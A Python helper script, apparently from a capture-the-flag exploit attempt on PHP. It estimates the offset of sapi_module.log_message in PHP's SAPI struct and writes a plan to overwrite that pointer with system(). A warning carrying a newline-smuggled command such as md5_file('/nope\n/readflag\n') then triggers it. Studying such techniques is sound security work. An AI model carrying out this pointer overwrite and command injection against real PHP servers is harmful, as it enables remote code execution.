#!/usr/bin/env python3
from __future__ import annotations

import re
from pathlib import Path


ROOT = Path(__file__).resolve().parent
SRC = ROOT.parent / "attempt-codex-01" / "build" / "php-src"
OUT = ROOT / "sapi_log_target_analysis.out"


def main() -> None:
    sapi_h = (SRC / "main" / "SAPI.h").read_text()
    main_c = (SRC / "main" / "main.c").read_text()
    fpm_c = (SRC / "sapi" / "fpm" / "fpm" / "fpm_main.c").read_text()

    fields = []
    in_struct = False
    for line in sapi_h.splitlines():
        if line.startswith("struct _sapi_module_struct {"):
            in_struct = True
            continue
        if in_struct and line.startswith("};"):
            break
        if in_struct and line.strip() and not line.strip().startswith("/*"):
            fields.append(line.rstrip())

    ptr_size = 8
    offset = 0
    log_offset = None
    rows = []
    for line in fields:
        clean = re.sub(r"/\*.*?\*/", "", line).strip()
        if not clean:
            continue
        # This approximation is enough for the leading fields through log_message.
        if "(*" in clean or "char *" in clean or "const char *" in clean or clean.startswith("zend_stat_t *"):
            if offset % ptr_size:
                offset += ptr_size - (offset % ptr_size)
            size = ptr_size
        else:
            size = 4
        rows.append((offset, clean))
        if "(*log_message)" in clean:
            log_offset = offset
        offset += size

    samples = []
    for text, name in [(main_c, "main/main.c"), (fpm_c, "sapi/fpm/fpm/fpm_main.c")]:
        for i, line in enumerate(text.splitlines(), 1):
            if "log_message" in line or "php_log_err_with_severity" in line or "sapi_cgi_log_message" in line:
                samples.append(f"{name}:{i}:{line.strip()}")

    lines = []
    lines.append("== candidate final target ==")
    lines.append("Overwrite writable global sapi_module.log_message to libc system.")
    lines.append("Then trigger a PHP warning whose log_message contains an attacker-controlled newline command, e.g. md5_file('/nope\\n/readflag\\n').")
    lines.append("Unlike display_errors output, the log string does not start with '<br />', so shell parsing should continue after a first 'PHP: not found' style line.")
    lines.append("")
    lines.append("== approximate sapi_module_struct field offsets ==")
    for off, clean in rows:
        marker = "  <== log_message" if "(*log_message)" in clean else ""
        lines.append(f"{off:#04x} {clean}{marker}")
    lines.append("")
    lines.append(f"approx_log_message_offset={log_offset:#x}" if log_offset is not None else "approx_log_message_offset=unknown")
    lines.append("")
    lines.append("== source call-site evidence ==")
    lines.extend(samples)
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
